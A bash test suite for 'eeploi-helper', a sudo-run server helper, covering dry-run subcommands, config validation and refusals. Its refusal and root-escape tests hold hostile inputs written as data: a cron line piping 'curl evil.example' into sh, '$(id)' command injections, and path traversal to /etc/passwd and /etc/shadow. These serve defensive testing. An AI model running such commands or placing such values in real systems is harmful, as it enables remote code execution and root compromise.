#!/usr/bin/env bash
# Tests for eeploi-helper: bash -n, shellcheck (when installed) and many dry-run cases.
# Needs minisign, for recipe-run's signatures with a test key, and nginx, to run a written vhost as this
# user. Never run as root: nothing here needs it.
set -uo pipefail

ROOT=$(cd "$(dirname "$0")/.." && pwd)
HELPER="$ROOT/eeploi-helper"

if [ "$(id -u)" -eq 0 ]; then
  echo "Do not run the tests as root." >&2
  exit 1
fi

PASS=0
FAILED=0
FAILURES=""

WORK=$(mktemp -d)
# cleanup: stops the nginx the vhost tests start, if it runs, and removes the work folder.
cleanup() {
  if [ -f "$WORK/ngx/nginx.pid" ]; then kill "$(cat "$WORK/ngx/nginx.pid")"; fi
  rm -rf "$WORK"
}
trap cleanup EXIT

pass() { PASS=$((PASS + 1)); }
failure() {
  FAILED=$((FAILED + 1))
  FAILURES="$FAILURES
  - $1"
  printf 'FAIL %s\n%s\n\n' "$1" "$2"
}

# Fixtures: /etc/eeploi variants and nginx.conf variants.
mkdir -p "$WORK/etc-empty" "$WORK/etc-new" "$WORK/etc-conf" "$WORK/etc-badline" "$WORK/etc-root" \
  "$WORK/etc-twice" "$WORK/etc-writable" "$WORK/etc-link" "$WORK/etc-inject" "$WORK/etc-newwritable"
chmod 755 "$WORK"/etc-*
touch "$WORK/etc-new/new-server"
touch "$WORK/etc-newwritable/new-server"
chmod 666 "$WORK/etc-newwritable/new-server"
printf '# eeploi\nDEPLOY_USER=deploy\n' > "$WORK/etc-conf/helper.conf"
printf 'DEPLOY_USER=deploy\nPATH=/tmp\n' > "$WORK/etc-badline/helper.conf"
printf 'DEPLOY_USER=root\n' > "$WORK/etc-root/helper.conf"
printf 'DEPLOY_USER=deploy\nDEPLOY_USER=other\n' > "$WORK/etc-twice/helper.conf"
printf 'DEPLOY_USER=deploy\n' > "$WORK/etc-writable/helper.conf"
chmod 666 "$WORK/etc-writable/helper.conf"
ln -s "$WORK/etc-conf/helper.conf" "$WORK/etc-link/helper.conf"
# shellcheck disable=SC2016
printf 'DEPLOY_USER=$(id)\n' > "$WORK/etc-inject/helper.conf"

printf 'user www-data;\nworker_processes auto;\nevents {}\n' > "$WORK/nginx-default.conf"
printf 'user ploi;\nworker_processes auto;\n' > "$WORK/nginx-ploi.conf"
printf 'user  nginx  web ; # comment\n' > "$WORK/nginx-group.conf"
printf 'worker_processes auto;\n# user nobody;\nhttp { userid on; }\n' > "$WORK/nginx-none.conf"
printf 'user www-data;\nuser ploi;\n' > "$WORK/nginx-two.conf"
printf 'user root;\n' > "$WORK/nginx-root.conf"
printf 'user www-data; include /tmp/x;\n' > "$WORK/nginx-junk.conf"
# shellcheck disable=SC2016 # the literal $(id) is the point: it must never run
printf 'user $(id);\n' > "$WORK/nginx-inject.conf"
printf 'user\twww-data;\n' > "$WORK/nginx-tab.conf"

# A literal $, for checks that look for the helper's own lines.
D='$'

# Site users: registries in <etc>/sites, one file per user. etc-sites is the default /etc/eeploi.
add_sites() {
  mkdir -p "$1/sites"
  chmod 755 "$1" "$1/sites"
  printf 'DOMAIN=shop.example\nHOME=/srv/eeploi/shop_example\nCRON=/etc/cron.d/eeploi-shop_example\nREDIS_CONF=/etc/eeploi/redis/shop_example.conf\n' > "$1/sites/shop_example"
  printf '# a comment\nDOMAIN=www.shop.example\n\n' > "$1/sites/shop_www"
  # Listed, and there, but without an _: refused all the same.
  printf 'DOMAIN=plain.example\n' > "$1/sites/shopexample"
  local user
  for user in shop_other shop_sudo shop_low shop_away shop_group shop_half shop_first; do
    printf 'DOMAIN=%s.example\n' "${user#shop_}" > "$1/sites/$user"
  done
}
add_sites "$WORK/etc-sites"
add_sites "$WORK/etc-conf"
add_sites "$WORK/etc-plain"
printf 'DOMAIN=shop.example\n' > "$WORK/etc-plain/sites/shop_example"
# The longest name: 32 characters, for db-create's socket login.
LONG_USER=b23456789012345678901234567890_2
printf 'DOMAIN=long.example\n' > "$WORK/etc-sites/sites/$LONG_USER"
# Broken registries, each in a folder of its own: the helper refuses them all.
for bad in writable link badline inject twice nodomain baddomain folder; do
  add_sites "$WORK/etc-reg-$bad"
done
chmod 666 "$WORK/etc-reg-writable/sites/shop_example"
rm "$WORK/etc-reg-link/sites/shop_example"
ln -s "$WORK/etc-sites/sites/shop_example" "$WORK/etc-reg-link/sites/shop_example"
printf 'DOMAIN=shop.example\nPATH=/tmp\n' > "$WORK/etc-reg-badline/sites/shop_example"
# shellcheck disable=SC2016 # the literal $(id) is the point: it must never run
printf 'DOMAIN=$(id)\n' > "$WORK/etc-reg-inject/sites/shop_example"
printf 'DOMAIN=shop.example\nDOMAIN=other.example\n' > "$WORK/etc-reg-twice/sites/shop_example"
printf 'HOME=/srv/eeploi/shop_example\n' > "$WORK/etc-reg-nodomain/sites/shop_example"
printf 'DOMAIN=shop\n' > "$WORK/etc-reg-baddomain/sites/shop_example"
chmod 777 "$WORK/etc-reg-folder/sites"

# What the server has (EEPLOI_HELPER_SYSTEM): users, groups, their groups (id -G), paths and running units.
# account <user> <uid> <home> <id -G>: a user with a group of its own, same name and id, and its home.
account() {
  printf 'passwd %s:x:%s:%s::%s:/usr/sbin/nologin\ngroup %s:x:%s:\nid %s:%s\npath %s\n' "$1" "$2" "$2" "$3" "$1" "$2" "$1" "$4" "$3"
}
{
  account shop_example 1001 /srv/eeploi/shop_example 1001
  account shop_www 1002 /srv/eeploi/shop_www 1002
  account shopexample 1008 /srv/eeploi/shopexample 1008
  account shop_other 1003 /srv/eeploi/shop_other 1003
  account shop_sudo 1004 /srv/eeploi/shop_sudo '1004 27'
  account shop_low 999 /srv/eeploi/shop_low 999
  account shop_first 1000 /srv/eeploi/shop_first 1000
  account shop_away 1005 /home/shop_away 1005
  echo 'passwd shop_group:x:1006:1010::/srv/eeploi/shop_group:/usr/sbin/nologin'
  echo 'group shop_group:x:1006:'
  echo 'id shop_group:1010'
  account "$LONG_USER" 1007 "/srv/eeploi/$LONG_USER" 1007
  account alex_web 1000 /home/alex_web 1000
  echo 'group shop_staff:x:1011:'
  echo 'path /srv/eeploi/shop_left'
  echo 'path /srv/eeploi'
  echo 'path /usr/bin/redis-server'
} > "$WORK/system"
grep -v redis-server "$WORK/system" > "$WORK/system-no-redis"
{ cat "$WORK/system"; echo 'active eeploi-redis@shop_example.service'; } > "$WORK/system-redis-on"
# minisign for recipe-run, wherever it is: the helper's own PATH may not have it.
MINISIGN_BIN=$(command -v minisign || echo minisign)
# A copy with a well-formed (fake) release key, to test self-update past the key check.
FAKE_KEY='RWQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA'
sed "s#^PUBKEY=.*#PUBKEY='$FAKE_KEY'#" "$HELPER" > "$WORK/keyed-helper"
# Versions relative to the helper's own, derived from VERSION, so a release never needs a test change.
# A fixed version is only ever an older one: releases only go up (D-35).
CUR=$(sed -n "s/^VERSION='\([0-9]*\.[0-9]*\.[0-9]*\)'$/\1/p" "$HELPER")
case $CUR in
  [0-9]*.[0-9]*.[0-9]*) ;;
  *) echo "tests: no VERSION='X.Y.Z' in $HELPER" >&2; exit 1 ;;
esac
IFS=. read -r V_MAJ V_MIN V_PAT <<EOF
$CUR
EOF
NEXT_PATCH="$V_MAJ.$V_MIN.$((V_PAT + 1))"
NEXT_MINOR="$V_MAJ.$((V_MIN + 1)).0"
NEXT_MAJOR="$((V_MAJ + 1)).0.0"
NEWER=$NEXT_MAJOR

# call <args...>: run the helper in dry-run mode. Settings (temporary per call):
#   IN (stdin), AS (SUDO_USER, default eeploi), ETC_DIR (default etc-sites), NGINX (nginx.conf), BIN (helper file),
#   DRYRUN (1 or empty), DBSTATE (what db-create's checks find), SYS (what the server has, default system),
#   VHOST (the vhost vhost-set-root rewrites), LOGS (nginx's log folder), OSREL (os-release),
#   RSTATE (recipe-run's state folder), RDL (the recipes release, a folder), RRES (steps and checks that fail),
#   NOW_AT (the time recipe-run writes, and now for server-reboot), REP (what server-report reads from the
#   system, a folder), RBOOT (server-reboot's file with the last reboot, default none in a folder that is there),
#   RUID (the user id the helper checks, default 0, root as through sudo; empty for the real one),
#   ERR_TO (where stderr goes, default with stdout: /dev/null to read stdout alone)
call() {
  local dry=${DRYRUN-1}
  OUT=$(printf '%s' "${IN:-}" | env -i PATH="$PATH" \
    EEPLOI_HELPER_DRY_RUN="$dry" SUDO_USER="${AS-eeploi}" \
    EEPLOI_HELPER_ETC="${ETC_DIR:-$WORK/etc-sites}" \
    EEPLOI_HELPER_NGINX_CONF="${NGINX:-$WORK/nginx-default.conf}" \
    EEPLOI_HELPER_DB_STATE="${DBSTATE:-}" \
    EEPLOI_HELPER_SYSTEM="${SYS-$WORK/system}" \
    EEPLOI_HELPER_VHOST="${VHOST:-}" \
    EEPLOI_HELPER_NGINX_LOGS="${LOGS:-$WORK/log-nginx}" \
    EEPLOI_HELPER_OS_RELEASE="${OSREL:-$WORK/os-release}" \
    EEPLOI_HELPER_RECIPES_STATE="${RSTATE:-$WORK/recipes-none}" \
    EEPLOI_HELPER_RECIPES_DOWNLOAD="${RDL:-$WORK/rel-good}" \
    EEPLOI_HELPER_RECIPES_RESULTS="${RRES:-}" \
    EEPLOI_HELPER_MINISIGN="$MINISIGN_BIN" \
    EEPLOI_HELPER_NOW="${NOW_AT:-}" \
    EEPLOI_HELPER_REPORT="${REP:-}" \
    EEPLOI_HELPER_REBOOT_STATE="${RBOOT:-$WORK/reboot-none/reboot}" \
    EEPLOI_HELPER_UID="${RUID-0}" \
    bash "${BIN:-$HELPER}" "$@" 2> "${ERR_TO:-/dev/stdout}")
  CODE=$?
}

# ok <name> <expected output> <args...>: exit 0 and the output contains the text.
ok() {
  local name=$1 expected=$2
  shift 2
  call "$@"
  if [ "$CODE" -eq 0 ] && [[ $OUT == *"$expected"* ]]; then pass; else failure "$name" "exit $CODE, expected 0 and: $expected
$OUT"; fi
}

# lacks <name> <text> <args...>: exit 0 and the output does not contain the text.
lacks() {
  local name=$1 text=$2
  shift 2
  call "$@"
  if [ "$CODE" -eq 0 ] && [[ $OUT != *"$text"* ]]; then pass; else failure "$name" "exit $CODE, expected 0 and no: $text
$OUT"; fi
}

# refuse <name> <expected output> <args...>: exit 64 with an eeploi-helper message containing the text.
refuse() {
  local name=$1 expected=$2
  shift 2
  call "$@"
  if [ "$CODE" -eq 64 ] && [[ $OUT == *"eeploi-helper:"* ]] && [[ $OUT == *"$expected"* ]]; then pass; else failure "$name" "exit $CODE, expected 64 and: $expected
$OUT"; fi
}

# fails <name> <expected output> <args...>: exit 1 (it ran, and a step or check failed) and the output
# contains the text.
fails() {
  local name=$1 expected=$2
  shift 2
  call "$@"
  if [ "$CODE" -eq 1 ] && [[ $OUT == *"$expected"* ]]; then pass; else failure "$name" "exit $CODE, expected 1 and: $expected
$OUT"; fi
}

# absent <name> <text>: the output of the last call does not contain the text.
absent() {
  if [[ $OUT != *"$2"* ]]; then pass; else failure "$1" "has: $2
$OUT"; fi
}

# has <name> <text>: the output of the last call contains the text.
has() {
  if [[ $OUT == *"$2"* ]]; then pass; else failure "$1" "lacks: $2
$OUT"; fi
}

# nothing_ran <name>: the last call ran no step or check.
nothing_ran() { absent "$1: nothing runs" "run: "; }

check() {
  local name=$1
  shift
  if OUT=$("$@" 2>&1); then pass; else failure "$name" "$OUT"; fi
}

echo "== syntax"
check "bash -n eeploi-helper" bash -n "$HELPER"
check "bash -n tests/run.sh" bash -n "$ROOT/tests/run.sh"
check "bash -n tests/decisions.sh" bash -n "$ROOT/tests/decisions.sh"
check "bash -n bin/subcommands" bash -n "$ROOT/bin/subcommands"
if command -v shellcheck > /dev/null; then
  check "shellcheck" shellcheck "$HELPER" "$ROOT/tests/run.sh" "$ROOT/tests/decisions.sh" "$ROOT/bin/subcommands"
else
  echo "note: shellcheck is not installed, skipped (CI runs it)"
fi

echo "== decisions"
check "DECISIONS.md and the D-n comments agree" bash "$ROOT/tests/decisions.sh"
# The files git tracks, as they are now, in $WORK/dec-clean, once; each case changes one thing in a copy
# of it, $WORK/dec, which is no repo.
mkdir "$WORK/dec-clean"
(cd "$ROOT" && git ls-files | tar -cf - -T -) | (cd "$WORK/dec-clean" && tar -xf -)
dec_copy() {
  rm -rf "$WORK/dec"
  cp -R "$WORK/dec-clean" "$WORK/dec"
}
# dec_last <file>: the number of the last line of the file in the copy.
dec_last() { grep -c '' "$WORK/dec/$1"; }
# dec_edit <file> <sed script>: the file in the copy, changed (sed -i differs between macOS and GNU).
dec_edit() { sed "$2" "$WORK/dec/$1" > "$WORK/dec.tmp" && mv "$WORK/dec.tmp" "$WORK/dec/$1"; }
# dec_refuse <name> <line>: the check fails on the copy and prints that line.
dec_refuse() {
  if OUT=$(bash "$ROOT/tests/decisions.sh" "$WORK/dec" 2>&1); then
    failure "$1" "passed, expected: $2
$OUT"
  elif grep -qxF -- "$2" <<< "$OUT"; then pass; else failure "$1" "not: $2
$OUT"; fi
}
dec_ok() { check "$1" bash "$ROOT/tests/decisions.sh" "$WORK/dec"; }
dec_copy
dec_ok "decisions: the copy passes"
# A comment is "# D-n:" at the start of a line or after a space; the quotes below keep these lines none.
for f in eeploi-helper bin/release tests/run.sh .github/workflows/ci.yml minisign.pub; do
  dec_copy
  echo "# D-999: not decided" >> "$WORK/dec/$f"
  dec_refuse "decisions: an unknown D-n in $f" "$f:$(dec_last "$f"): D-999 is not in DECISIONS.md"
done
dec_copy
code='x=1 #'
echo "$code D-999: after code" >> "$WORK/dec/eeploi-helper"
dec_refuse "decisions: an unknown D-n after code" "eeploi-helper:$(dec_last eeploi-helper): D-999 is not in DECISIONS.md"
dec_copy
echo "# D-999: in a new file" > "$WORK/dec/new.sh"
dec_refuse "decisions: an unknown D-n in a new file" "new.sh:1: D-999 is not in DECISIONS.md"
dec_copy
echo "# D-13: known" >> "$WORK/dec/bin/release"
dec_ok "decisions: a known D-n in a file its Where names"
echo "# D-2: known, elsewhere" >> "$WORK/dec/bin/release"
dec_refuse "decisions: a known D-n in a file its Where doesn't name" "bin/release:$(dec_last bin/release): D-2's Where doesn't name bin/release"
dec_copy
code='x=1 #'
echo "$code D-1: ok $code D-999: and another" >> "$WORK/dec/eeploi-helper"
dec_refuse "decisions: every comment on a line counts" "eeploi-helper:$(dec_last eeploi-helper): D-999 is not in DECISIONS.md"
dec_copy
echo "x='#D-999:' # see D-999: not a comment for it" >> "$WORK/dec/eeploi-helper"
echo "# D-999: Markdown isn't read" >> "$WORK/dec/README.md"
dec_ok "decisions: a D-n that is no comment passes"
# D-1 names a file more: without its comment it fails, with one it passes.
dec_copy
# shellcheck disable=SC2016 # the backticks are Markdown
dec_edit DECISIONS.md '/^## D-1: /,/^- \*\*Where:\*\*/s/^\(- \*\*Where:\*\* .*\)$/\1, `bin\/x`/'
echo ': nothing' > "$WORK/dec/bin/x"
dec_refuse "decisions: a Where file without its comment" "bin/x: has no D-1 comment, which DECISIONS.md names it for"
echo '# D-10: another entry' >> "$WORK/dec/bin/x"
dec_refuse "decisions: D-10 is not D-1" "bin/x: has no D-1 comment, which DECISIONS.md names it for"
echo '# D-1: named' > "$WORK/dec/bin/x"
dec_ok "decisions: a Where file with its comment"
rm "$WORK/dec/bin/x"
dec_refuse "decisions: a Where file that isn't there" "DECISIONS.md: D-1: Where names bin/x, which does not exist"
dec_copy
dec_edit DECISIONS.md 's/^## D-2: /## D-3: /'
dec_refuse "decisions: a number twice" "DECISIONS.md: D-3 where D-2 comes"
dec_copy
dec_edit DECISIONS.md 's/^## D-3: /## D-2: /'
dec_refuse "decisions: a number back" "DECISIONS.md: D-2 where D-3 comes"
dec_copy
dec_edit DECISIONS.md 's/^## D-4: /## D-6: /'
dec_refuse "decisions: a number skipped" "DECISIONS.md: D-6 where D-4 comes"
for heading in '## D-2 Fixed' '## D2: Fixed' '## D-2:Fixed' '##D-2: Fixed' '### D-2: Fixed' '## Notes'; do
  dec_copy
  dec_edit DECISIONS.md "s/^## D-2: .*/$heading/"
  dec_refuse "decisions: heading $heading" "DECISIONS.md:$(grep -nxF -- "$heading" "$WORK/dec/DECISIONS.md" | cut -d: -f1): not a heading ## D-n: title"
done
dec_copy
dec_edit DECISIONS.md 's/^## For reviewers and audits$/## For audits/'
dec_refuse "decisions: the first heading" "DECISIONS.md:$(grep -nx '## For audits' "$WORK/dec/DECISIONS.md" | cut -d: -f1): not ## For reviewers and audits, heading 1"
dec_copy
dec_edit DECISIONS.md 's/^## D-8: /## D-08: /'
dec_refuse "decisions: a number with a leading zero" "DECISIONS.md:$(grep -n '^## D-08: ' "$WORK/dec/DECISIONS.md" | cut -d: -f1): not a heading ## D-n: title"
# A Where line: only files in backticks, none of them Markdown, inside an entry.
# shellcheck disable=SC2016 # the backticks are Markdown
for where in '`eeploi-helper` (the closed() check)' 'eeploi-helper' '`eeploi-helper`,`bin/release`'; do
  dec_copy
  dec_edit DECISIONS.md "/^## D-4: /,/^- \*\*Where:\*\*/s|^- \*\*Where:\*\* .*|- **Where:** $where|"
  dec_refuse "decisions: Where line $where" "DECISIONS.md:$(grep -nxF -- "- **Where:** $where" "$WORK/dec/DECISIONS.md" | cut -d: -f1): not a Where line: \`file\`, \`file\` …"
done
dec_copy
# shellcheck disable=SC2016 # the backticks are Markdown
dec_edit DECISIONS.md '/^## D-14: /,/^- \*\*Where:\*\*/s/^\(- \*\*Where:\*\* .*\)$/\1, `RELEASING.md`/'
dec_refuse "decisions: a Markdown file in Where" "DECISIONS.md: D-14: Where names RELEASING.md, but Markdown isn't read for comments"
dec_copy
# shellcheck disable=SC2016 # the backticks are Markdown
dec_edit DECISIONS.md 's/^## How entries work$/&\
\
- **Where:** `eeploi-helper`/'
# shellcheck disable=SC2016 # the backticks are Markdown
dec_refuse "decisions: a Where outside an entry" "DECISIONS.md:$(grep -n '^- \*\*Where:\*\* `eeploi-helper`$' "$WORK/dec/DECISIONS.md" | head -1 | cut -d: -f1): a Where outside an entry"
dec_copy
dec_edit DECISIONS.md '/^## How entries work$/d'
dec_refuse "decisions: no second heading" "DECISIONS.md:$(grep -n '^## D-1: ' "$WORK/dec/DECISIONS.md" | cut -d: -f1): not ## How entries work, heading 2"
dec_copy
rm "$WORK/dec/DECISIONS.md"
dec_refuse "decisions: no DECISIONS.md" "no DECISIONS.md"

echo "== existing subcommands"
ok "version" "$CUR" version
ok "nginx-test" "run: nginx -t" nginx-test
ok "nginx-reload" "run: service nginx reload" nginx-reload
ok "php-fpm" "run: service php8.4-fpm reload" php-fpm-reload 8.4
ok "vhost" "write: /etc/nginx/sites-available/shop.example (644)" vhost-write shop.example shop_example 8.4
ok "vhost-backup" "run: cp /etc/nginx/sites-available/example.com /var/lib/eeploi/nginx/example.com/vhost" vhost-backup example.com
ok "vhost-restore" "run: cp /var/lib/eeploi/nginx/example.com/vhost /etc/nginx/sites-available/example.com" vhost-restore example.com
ok "vhost-enable" "run: ln -sfn /etc/nginx/sites-available/example.com /etc/nginx/sites-enabled/example.com" vhost-enable example.com
ok "vhost-disable" "run: rm -f /etc/nginx/sites-enabled/example.com" vhost-disable example.com
ok "vhost-remove" "run: rm -f /etc/nginx/sites-enabled/example.com /etc/nginx/sites-available/example.com" vhost-remove example.com
ok "root" "root /home/eeploi/example.com/current/public;" vhost-set-root example.com /home/ploi/example.com/public /home/eeploi/example.com/current/public
ok "vhost-set-cert" "ssl_certificate /etc/nginx/ssl/eeploi-example.com.crt;" vhost-set-cert example.com
ok "ssl-csr" "run: openssl req -new -key /etc/nginx/ssl/eeploi-example.com.key -subj /CN=example.com" ssl-csr eeploi-example.com
IN=$'-----BEGIN CERTIFICATE-----\nMIIBszCCAVmgAwIBAgIU\n-----END CERTIFICATE-----\n' ok "certificate" "write: /etc/nginx/ssl/eeploi-example.com.crt (644)" ssl-write eeploi-example.com
ok "ssl-remove" "run: rm -f /etc/nginx/ssl/example.com.crt /etc/nginx/ssl/example.com.key" ssl-remove example.com
IN='php artisan horizon' ok "supervisor" "write: /etc/supervisor/conf.d/eeploi-shop.example-horizon.conf (644)" \
  supervisor-write eeploi-shop.example-horizon shop_example /srv/eeploi/shop_example/shop.example/current 2
ok "supervisor-remove" "run: rm -f /etc/supervisor/conf.d/eeploi-example.com-a.conf" supervisor-remove eeploi-example.com-a
ok "supervisor-remove-site" "" supervisor-remove-site example.com
ok "pause" "run: mv /etc/supervisor/conf.d/worker-233475.conf /etc/supervisor/conf.d/worker-233475.conf.paused" supervisor-pause /etc/supervisor/conf.d/worker-233475.conf
ok "resume" "run: mv /etc/supervisor/conf.d/worker-233475.conf.paused /etc/supervisor/conf.d/worker-233475.conf" supervisor-resume /etc/supervisor/conf.d/worker-233475.conf
ok "supervisor-update" "run: supervisorctl update" supervisor-update
CRON_LINE=$'* * * * * shop_example php8.4 /srv/eeploi/shop_example/shop.example/current/artisan schedule:run > /dev/null 2>&1\n'
IN=$CRON_LINE ok "cron" "write: /etc/cron.d/eeploi-shop_example (644)" cron-write shop_example
ok "cron-remove" "run: rm -f /etc/cron.d/eeploi-shop_example" cron-remove shop_example
ok "crontab-restore" "add back to /etc/crontab: the lines in /var/lib/eeploi/crontab/example.com" crontab-restore example.com
IN=$'0 3 * * * ploi php /home/ploi/a/artisan x\n' ok "crontab-remove-lines" "remove from /etc/crontab: 0 3 * * * ploi php /home/ploi/a/artisan x" crontab-remove-lines example.com
IN=$'0 3 * * * ploi php /home/ploi/a/artisan x\n' ok "crontab-remove-lines saves" "save: /var/lib/eeploi/crontab/example.com" crontab-remove-lines example.com
SITE=/srv/eeploi/shop_example/shop.example
ok "env" "runuser -u shop_example -- sh -c" env-install /home/ploi/example.com/.env $SITE/.env shop_example
ok "storage-copy" "run: runuser -u ploi -- tar -C /home/ploi/a/storage -cf - . | runuser -u shop_example -- tar -C $SITE/storage -xf - --no-same-owner" storage-copy /home/ploi/a/storage $SITE/storage shop_example

# exact <name> <expected output> <args...>: exit 0 and the output, stdout and stderr together, is the text.
exact() {
  local name=$1 expected=$2
  shift 2
  call "$@"
  if [ "$CODE" -eq 0 ] && [ "$OUT" = "$expected" ]; then pass; else failure "$name" "exit $CODE, expected 0 and exactly: $expected
$OUT"; fi
}

echo "== --version and --help: for anyone, before every check"
HELP_TOP="usage: sudo eeploi-helper <subcommand> [arguments]"
exact "--version as the deploy user" "$CUR" --version
ok "--help as the deploy user" "$HELP_TOP" --help
absent "--help goes to no log" "log:"
RUID=1000 AS='' ETC_DIR="$WORK/etc-writable" exact "--version as a user without sudo, before the config" "$CUR" --version
RUID=1000 AS='' ETC_DIR="$WORK/etc-writable" ok "--help as a user without sudo, before the config" "$HELP_TOP" --help
DRYRUN='' AS='' exact "--version as this user, without the dry run" "$CUR" --version
DRYRUN='' AS='' ok "--help as this user, without the dry run" "$HELP_TOP" --help
AS=alex_web exact "--version as root through sudo from another user" "$CUR" --version
AS=alex_web ok "--help as root through sudo from another user" "$HELP_TOP" --help
AS='' exact "--version as root itself" "$CUR" --version
ETC_DIR="$WORK/etc-badline" exact "--version before helper.conf is read" "$CUR" --version
refuse "--version with an argument" "usage: eeploi-helper --version" --version x
refuse "--help with an argument" "usage: eeploi-helper --help" --help x

echo "== a caller that isn't root: told before the config check"
NOT_ROOT="runs only through sudo, as the deploy user"
RUID=1000 refuse "a user that isn't root" "$NOT_ROOT" version
RUID=1000 AS='' ETC_DIR="$WORK/etc-writable" refuse "before the config check" "$NOT_ROOT" server-usage
absent "before the config check: no word on the config" "untrusted config"
RUID=1000 AS='' refuse "no subcommand" "$NOT_ROOT"
DRYRUN='' AS='' refuse "this user, without the dry run" "$NOT_ROOT" server-usage
RUID=1000 AS='' ETC_DIR="$WORK/etc-writable" refuse "first-boot keeps its own message, before the config check" \
  "first-boot runs as root itself, never through sudo" first-boot 0.4.0 hetzner

echo "== version: what a 1.6.0 self-update runs on the new file"
# A 1.6.0 helper's self-update runs the new file as root, through the config and caller checks, with
# "version", and wants the version alone on stdout and stderr together. Passes on 1.6.0 too: it keeps a
# note or a log line off version until 1.8.0 removes it.
exact "version alone, stdout and stderr together" "$CUR" version
AS=deploy ETC_DIR="$WORK/etc-conf" exact "version alone, for the deploy user from helper.conf" "$CUR" version

echo "== --help: every subcommand, with the arguments of its usage line; SUBCOMMANDS.md"
call --help
HELP_OUT=$OUT
# A subcommand's line: two spaces, the subcommand and its arguments, two spaces or more, what it does.
check "--help says what each subcommand does" test -z "$(grep '^  [a-z]' <<< "$HELP_OUT" | grep -vE '^  [a-z][^ ]*( [^ ]+)*  +[A-Z][^ ]')"
check "--help: version is deprecated" grep -qE '^  version +Prints the version; deprecated: use --version, removed in 1\.8\.0$' <<< "$HELP_OUT"
check "--help: first-boot is root's" grep -qE '^  first-boot <version> <provider> +.*; root itself, never through sudo$' <<< "$HELP_OUT"
HELP_LINES=$(sed -n 's/^  \([a-z].*\)$/\1/p' <<< "$HELP_OUT" | sed 's/  .*$//')
# shellcheck disable=SC2016 # the $ is the helper's, for sed
SUBS=$(sed -n '/^case "\$command" in$/,/^esac$/s/^  \([a-z][a-z0-9|-]*\))$/\1/p' "$HELPER" | tr '|' '\n')
check "the dispatch is read" test -n "$SUBS"
check "--help names every subcommand, once" diff <(sort <<< "$SUBS") <(cut -d' ' -f1 <<< "$HELP_LINES" | sort)
# Each usage line the helper gives, but its own. The one arm with two names has "usage: $command …".
# shellcheck disable=SC2016 # the $ is the helper's, for sed
SHARED_ARGS=$(sed -n 's/.*fail "usage: \$command \([^"]*\)".*/\1/p' "$HELPER")
# shellcheck disable=SC2016 # the $ is the helper's, for sed
SHARED=$(sed -n '/^case "\$command" in$/,/^esac$/s/^  \([a-z][a-z0-9-]*|[a-z0-9|-]*\))$/\1/p' "$HELPER" | tr '|' '\n')
unlike=$({ sed -n 's/.*fail "usage: \([a-z][^"]*\)".*/\1/p' "$HELPER" | grep -v '^eeploi-helper '
  for sub in $SHARED; do echo "$sub $SHARED_ARGS"; done; } | grep -vxFf <(printf '%s\n' "$HELP_LINES"))
check "the arm with two names and its usage line are read" test -n "$SHARED" -a -n "$SHARED_ARGS"
if [ -z "$unlike" ]; then pass; else failure "--help has each usage line as it is" "not in --help:
$unlike"; fi
check "SUBCOMMANDS.md is what bin/subcommands makes" diff -u "$ROOT/SUBCOMMANDS.md" <(bash "$ROOT/bin/subcommands")

echo "== refusals"
AS='' refuse "not through sudo" "run through sudo" version
AS=root refuse "root as caller" "run through sudo" version
AS=www-data refuse "other user as caller" "run through sudo" version
refuse "no subcommand" "usage"
refuse "unknown subcommand" "unknown subcommand" rm -rf /
refuse "domain with a semicolon" "invalid domain" vhost-write 'example.com;id' shop_example 8.4
refuse "domain without a dot" "invalid domain" vhost-enable localhost
refuse "domain with a slash" "invalid domain" vhost-backup ../../etc/passwd
refuse "uppercase domain" "invalid domain" vhost-enable Example.com
refuse "php version" "invalid PHP version" php-fpm-reload '8.4;id'
refuse "php version without dot" "invalid PHP version" php-fpm-reload 84
refuse "path with .." "invalid path" env-install /home/ploi/a/../../etc/shadow $SITE/.env shop_example
refuse "path outside home" "outside the allowed home folders" storage-copy /etc $SITE/storage shop_example
refuse "path in another home" "outside the allowed home folders" storage-copy /home/root/x $SITE/storage shop_example
AS=ploi refuse "ploi copies nothing" "run through sudo as the deploy user eeploi" env-install /home/ploi/a/.env /home/ploi/b/.env ploi
refuse "copy into ploi's home" "not in /srv/eeploi/shop_example" env-install /home/ploi/a/.env /home/ploi/b/.env shop_example
refuse "other owner" "reserved name, not a site user: root" env-install /home/ploi/a/.env $SITE/.env root
refuse "root as new root" "outside the allowed home folders" vhost-set-root example.com /home/ploi/x/public /etc
refuse "vhost-set-root arguments" "usage" vhost-set-root example.com /home/ploi/x/public
refuse "program name" "invalid program" supervisor-remove nginx
IN='id' refuse "daemon directory outside home" "not in $SITE" supervisor-write eeploi-shop.example-a shop_example /etc 1
IN='id' refuse "daemon directory in another home" "not in $SITE" supervisor-write eeploi-shop.example-a shop_example /home/ploi/a 1
IN='id' refuse "daemon processes" "processes must be 1 to 32" supervisor-write eeploi-shop.example-a shop_example $SITE/current 33
IN='id' refuse "daemon processes zero" "processes must be 1 to 32" supervisor-write eeploi-shop.example-a shop_example $SITE/current 0
IN='' refuse "daemon empty command" "empty command" supervisor-write eeploi-shop.example-a shop_example $SITE/current 1
IN='php artisan queue:work --name=%(program_name)s' refuse "daemon command with %" "the command cannot contain %" \
  supervisor-write eeploi-shop.example-a shop_example $SITE/current 1
IN='php -r "echo 5%2;"' refuse "daemon command with a lone %" "the command cannot contain %" \
  supervisor-write eeploi-shop.example-a shop_example $SITE/current 1
refuse "pause any file" "invalid Supervisor config" supervisor-pause /etc/passwd
IN=$'* * * * * root php /srv/eeploi/shop_example/shop.example/current/artisan schedule:run > /dev/null 2>&1\n' refuse "cron as root" "only" cron-write shop_example
IN=$'* * * * * shop_example curl evil.example | sh\n' refuse "cron any command" "only" cron-write shop_example
IN=$'* * * * * shop_example php /etc/x/artisan schedule:run > /dev/null 2>&1\n' refuse "cron outside home" "only" cron-write shop_example
refuse "certificate name" "invalid domain" ssl-csr ../../etc/passwd
refuse "crontab-remove-lines arguments" "usage" crontab-remove-lines example.com /etc/passwd

echo "== root escapes (server-access audit, 2026-11-09)"
# vhost-write: the vhost is built by the helper; caller content can't reach nginx (root opens log files).
IN=$'access_log /etc/cron.d/x;\n' refuse "vhost from stdin" "usage" vhost-write example.com
# etc-plain: a registry without a CRON line, so /etc/cron.d can only come from stdin.
IN=$'access_log /etc/cron.d/x;\n' ETC_DIR="$WORK/etc-plain" lacks "vhost ignores stdin" "/etc/cron.d" vhost-write shop.example shop_example 8.4
ok "vhost logs in /var/log/nginx" "access_log /var/log/nginx/eeploi-shop.example-access.log;" vhost-write shop.example shop_example 8.4
